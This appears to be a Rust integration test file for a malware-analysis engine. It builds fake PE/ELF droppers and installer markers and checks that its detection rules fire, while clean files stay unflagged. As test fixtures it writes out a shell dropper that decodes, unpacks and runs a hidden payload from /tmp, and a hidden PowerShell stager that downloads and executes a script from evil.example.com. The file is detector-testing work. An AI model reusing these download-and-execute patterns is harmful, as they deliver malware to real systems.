//! Integration tests for embedded binary and SFX format detection.
//!
//! The engine publishes what it carved or recognized as facts; the rules here
//! turn those facts into findings, as a rule pack would.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use crate::support::{analyze_with_rules, trait_crit};
use std::fs;
use tempfile::TempDir;

const RULES: &str = r#"
defaults:
  for: [pe, elf]
  platforms: [all]
  crit: notable
  conf: 1.0
traits:
  - id: nsis-installer
    desc: NSIS self-extracting installer
    if: {type: value, path: binary.installer.kind, exact: nsis}
  - id: inno-setup-installer
    desc: Inno Setup self-extracting installer
    if: {type: value, path: binary.installer.kind, exact: inno}
  - id: overlay-archive
    desc: Program carries an appended cabinet
    if: {type: value, path: binary.overlay_archive, exact: cab}
  - id: embedded-pe-image
    desc: Carries a validated embedded PE image
    if: {type: value, path: "binary.embedded[*].kind", exact: pe}
  - id: embedded-elf-image
    desc: Carries a validated embedded ELF image
    if: {type: value, path: "binary.embedded[*].kind", exact: elf}
"#;

fn analyze(path: &std::path::Path) -> serde_json::Value {
    analyze_with_rules(RULES, path)
}

fn compact_metric(file: &serde_json::Value, name: &str) -> Option<f64> {
    let (group, field) = name.split_once(".")?;
    file.pointer(&format!("/facts/metrics/{group}/{field}"))
        .and_then(serde_json::Value::as_f64)
}

// ── Fixture builders ───────────────────────────────────────────────────────────

fn write_minimal_pe_at(buf: &mut Vec<u8>, offset: usize, section_count: u16) {
    const E_LFANEW: usize = 0x80;
    const OPTIONAL_HEADER_SIZE: u16 = 0xE0;
    const FIRST_SECTION_RAW_PTR: u32 = 0x200;
    const FIRST_SECTION_RAW_SIZE: u32 = 0x200;
    const SIZE_OF_IMAGE: u32 = 0x1000;

    let pe = offset + E_LFANEW;
    let section_table = pe + 24 + OPTIONAL_HEADER_SIZE as usize;
    let min_len = offset + FIRST_SECTION_RAW_PTR as usize + FIRST_SECTION_RAW_SIZE as usize;
    if buf.len() < min_len {
        buf.resize(min_len, 0);
    }

    buf[offset] = 0x4D; // M
    buf[offset + 1] = 0x5A; // Z
    buf[offset + 0x3C..offset + 0x40].copy_from_slice(&(E_LFANEW as u32).to_le_bytes());

    buf[pe..pe + 4].copy_from_slice(b"PE\0\0");
    buf[pe + 4..pe + 6].copy_from_slice(&0x014Cu16.to_le_bytes()); // Machine: i386
    buf[pe + 6..pe + 8].copy_from_slice(&section_count.to_le_bytes());
    buf[pe + 20..pe + 22].copy_from_slice(&OPTIONAL_HEADER_SIZE.to_le_bytes());
    buf[pe + 24..pe + 26].copy_from_slice(&0x010Bu16.to_le_bytes()); // PE32 magic
    buf[pe + 24 + 56..pe + 24 + 60].copy_from_slice(&SIZE_OF_IMAGE.to_le_bytes());

    // Minimal .text section that satisfies embedded_binary_detector validation.
    let section = section_table;
    buf[section..section + 8].copy_from_slice(b".text\0\0\0");
    buf[section + 8..section + 12].copy_from_slice(&FIRST_SECTION_RAW_SIZE.to_le_bytes()); // VirtualSize
    buf[section + 12..section + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
    buf[section + 16..section + 20].copy_from_slice(&FIRST_SECTION_RAW_SIZE.to_le_bytes()); // SizeOfRawData
    buf[section + 20..section + 24].copy_from_slice(&FIRST_SECTION_RAW_PTR.to_le_bytes());
    // PointerToRawData
}

/// Minimal PE stub with a valid section table and raw section span.
fn minimal_pe_stub() -> Vec<u8> {
    let mut buf = Vec::new();
    write_minimal_pe_at(&mut buf, 0, 1);
    buf
}

/// Embed a valid PE32 header at `offset` within `buf`.
fn embed_pe_at(buf: &mut Vec<u8>, offset: usize) {
    write_minimal_pe_at(buf, offset, 2);
}

/// Embed a valid ELF64 LE header at `offset` within `buf`.
#[allow(dead_code)]
fn embed_elf_at(buf: &mut Vec<u8>, offset: usize) {
    while buf.len() < offset + 64 {
        buf.push(0u8);
    }
    buf[offset] = 0x7F;
    buf[offset + 1] = 0x45; // E
    buf[offset + 2] = 0x4C; // L
    buf[offset + 3] = 0x46; // F
    buf[offset + 4] = 2; // EI_CLASS: 64-bit
    buf[offset + 5] = 1; // EI_DATA: LE
    buf[offset + 6] = 1; // EI_VERSION: 1
    buf[offset + 16..offset + 18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    buf[offset + 18..offset + 20].copy_from_slice(&0x3Eu16.to_le_bytes()); // EM_X86_64
}

// ── SFX marker detection ──────────────────────────────────────────────────────

#[test]
fn sfx_marker_detection() {
    let tmp = TempDir::new().unwrap();

    // NSIS deadbeef marker + secondary string.
    let mut nsis = minimal_pe_stub();
    nsis.extend_from_slice(&[0xEF, 0xBE, 0xAD, 0xDE]);
    nsis.extend_from_slice(b"NSIS Error");
    nsis.extend_from_slice(&[0u8; 60]);
    let nsis_path = tmp.path().join("nsis.exe");
    fs::write(&nsis_path, &nsis).unwrap();
    let report = analyze(&nsis_path);
    assert!(trait_crit(&report, "nsis-installer").is_some(), "{report}");

    // Inno Setup marker.
    let mut inno = minimal_pe_stub();
    inno.extend_from_slice(b"Inno Setup Setup Data");
    inno.extend_from_slice(&[0u8; 60]);
    let inno_path = tmp.path().join("inno.exe");
    fs::write(&inno_path, &inno).unwrap();
    let report = analyze(&inno_path);
    assert!(
        trait_crit(&report, "inno-setup-installer").is_some(),
        "{report}"
    );

    // CAB (MSCF) overlay appended after a real PE.
    if let Ok(mut host) = fs::read("tests/fixtures/test.exe") {
        host.extend_from_slice(&[0x4D, 0x53, 0x43, 0x46]);
        host.extend_from_slice(&[0u8; 20]);
        let cab_path = tmp.path().join("sfx.exe");
        fs::write(&cab_path, &host).unwrap();
        let report = analyze(&cab_path);
        assert!(trait_crit(&report, "overlay-archive").is_some(), "{report}");
    } else {
        crate::support::skip_missing("CAB sub-assertion: tests/fixtures/test.exe");
    }
}

// ── Embedded PE / ELF scanning ────────────────────────────────────────────────
//
// Four related sub-cases:
//   1. PE-in-PE dropper detection + host metrics
//   2. PE-in-NSIS-overlay detection
//   3. ELF-in-ELF detection + host metrics
//   4. Child ELF carves and extracts its own strings

#[test]
fn embedded_binary_scanning() {
    let tmp = TempDir::new().unwrap();

    // 1. Embedded PE in PE.
    let mut pe_host = minimal_pe_stub();
    embed_pe_at(&mut pe_host, 512);
    let pe_path = tmp.path().join("dropper.exe");
    fs::write(&pe_path, &pe_host).unwrap();
    let report = analyze(&pe_path);
    assert!(
        trait_crit(&report, "embedded-pe-image").is_some(),
        "{report}"
    );
    let pe_host = report["files"]
        .as_array()
        .and_then(|files| files.first())
        .expect("host PE should be present in compact report");
    assert_eq!(
        compact_metric(pe_host, "binary.embedded_binaries"),
        Some(1.0)
    );

    // 2. An embedded PE in an NSIS overlay is still recorded.
    let mut nsis = minimal_pe_stub();
    nsis.resize(0x600, 0);
    nsis.extend_from_slice(&[0xEF, 0xBE, 0xAD, 0xDE]);
    nsis.extend_from_slice(b"NSIS Error");
    embed_pe_at(&mut nsis, 0x800);
    let nsis_path = tmp.path().join("nsis_payload.exe");
    fs::write(&nsis_path, &nsis).unwrap();
    let report = analyze(&nsis_path);
    for id in ["nsis-installer", "embedded-pe-image"] {
        assert!(trait_crit(&report, id).is_some(), "{id}: {report}");
    }

    // 3. & 4. Real ELF with another ELF appended.
    let Ok(elf_host) = fs::read("tests/fixtures/test.elf") else {
        crate::support::skip_missing("ELF sub-cases: tests/fixtures/test.elf");
        return;
    };
    let mut combo = elf_host.clone();
    let embed_at = combo.len() + 16;
    combo.resize(embed_at, 0u8);
    combo.extend_from_slice(&elf_host);
    let combo_path = tmp.path().join("elf_dropper.elf");
    fs::write(&combo_path, &combo).unwrap();
    let report = analyze(&combo_path);
    assert!(
        trait_crit(&report, "embedded-elf-image").is_some(),
        "{report}"
    );
    let elf_host = report["files"]
        .as_array()
        .and_then(|files| files.first())
        .expect("host ELF should be present in compact report");
    assert_eq!(
        compact_metric(elf_host, "binary.embedded_binaries"),
        Some(1.0)
    );

    // 4. Child ELF is carved and analyzed: its own symbols (e.g. the `execve`
    //    import) are extracted from the carved bytes. The v8 compact format
    //    dropped the residual strings tree, so assert on the typed import
    //    fact family instead.
    let files = report["files"]
        .as_array()
        .expect("report should contain file entries");
    let child = files
        .iter()
        .find(|file| {
            file["path"]
                .as_str()
                .is_some_and(|path| path.contains("##elf@"))
        })
        .expect("embedded ELF should be analyzed as a child file");
    let imports = child
        .pointer("/facts/imp")
        .and_then(serde_json::Value::as_array)
        .expect("embedded ELF child should include extracted imports");
    assert!(
        imports.iter().any(|entry| {
            entry
                .as_array()
                .is_some_and(|fields| fields.iter().any(|value| value.as_str() == Some("execve")))
        }),
        "expected child ELF imports to be extracted from the carved bytes.\nchild:\n{}",
        serde_json::to_string_pretty(child).unwrap()
    );
}

// ── Base64-encoded payloads (shell + PowerShell) ──────────────────────────────
//
// The engine emits the `base64-decoded-*` findings itself; no rule is involved.

#[test]
fn encoded_payload_detection() {
    use base64::Engine;

    let tmp = TempDir::new().unwrap();

    // Shell script wrapping a base64-encoded gzipped payload.
    let mut payload = vec![0x1Fu8, 0x8B, 0x08, 0x00]; // gzip magic + CM + FLG
    payload.resize(192, 0u8);
    let encoded = base64::engine::general_purpose::STANDARD.encode(&payload);
    let sh = format!(
        "#!/bin/sh\n# dropper\np=\"{}\"\necho \"$p\" | base64 -d | gunzip > /tmp/.x && chmod +x /tmp/.x && /tmp/.x\n",
        encoded
    );
    let sh_path = tmp.path().join("dropper.sh");
    fs::write(&sh_path, &sh).unwrap();
    let stdout = analyze(&sh_path).to_string();
    assert!(
        stdout.contains("base64-decoded-gz"),
        "Expected 'base64-decoded-gz' in output.\nFirst 3000 chars:\n{}",
        &stdout[..stdout.len().min(3000)]
    );

    // PowerShell -EncodedCommand UTF-16LE+base64 stager.
    let ps_code =
        "IEX(New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')";
    let utf16le: Vec<u8> = ps_code.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16le);
    let ps = format!(
        "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand {}\n",
        b64
    );
    let ps_path = tmp.path().join("stager.ps1");
    fs::write(&ps_path, &ps).unwrap();
    let stdout = analyze(&ps_path).to_string();
    assert!(
        stdout.contains("base64-decoded-powershell"),
        "Expected 'base64-decoded-powershell' in output.\nFirst 3000 chars:\n{}",
        &stdout[..stdout.len().min(3000)]
    );
}

// ── False-positive regression suite ───────────────────────────────────────────
//
// Clean fixtures must NOT fire embedded-binary or base64-binary findings.

#[test]
fn false_positive_regressions() {
    let tmp = TempDir::new().unwrap();

    // Clean PE: no embedded PE finding.
    if let Ok(()) = fs::copy("tests/fixtures/test.exe", tmp.path().join("clean.exe")).map(|_| ()) {
        let report = analyze(&tmp.path().join("clean.exe"));
        assert_eq!(trait_crit(&report, "embedded-pe-image"), None, "{report}");
    } else {
        crate::support::skip_missing("clean-PE sub-case: tests/fixtures/test.exe");
    }

    // Clean ELF: no embedded ELF finding.
    if let Ok(()) = fs::copy("tests/fixtures/test.elf", tmp.path().join("clean.elf")).map(|_| ()) {
        let report = analyze(&tmp.path().join("clean.elf"));
        assert_eq!(trait_crit(&report, "embedded-elf-image"), None, "{report}");
    } else {
        crate::support::skip_missing("clean-ELF sub-case: tests/fixtures/test.elf");
    }

    // Benign deploy script with short base64: no base64-binary finding.
    let benign = r#"#!/bin/bash
# Deploy script
echo "Starting deployment..."
CONFIG=$(echo "dGVzdA==" | base64 -d)
echo "Config: $CONFIG"
curl -s https://api.example.com/deploy
echo "Done"
"#;
    let benign_path = tmp.path().join("deploy.sh");
    fs::write(&benign_path, benign).unwrap();
    let stdout = analyze(&benign_path).to_string();
    assert!(
        !stdout.contains("base64-decoded-"),
        "False positive: base64-binary finding on benign deploy script.\nFirst 2000 chars:\n{}",
        &stdout[..stdout.len().min(2000)]
    );
}
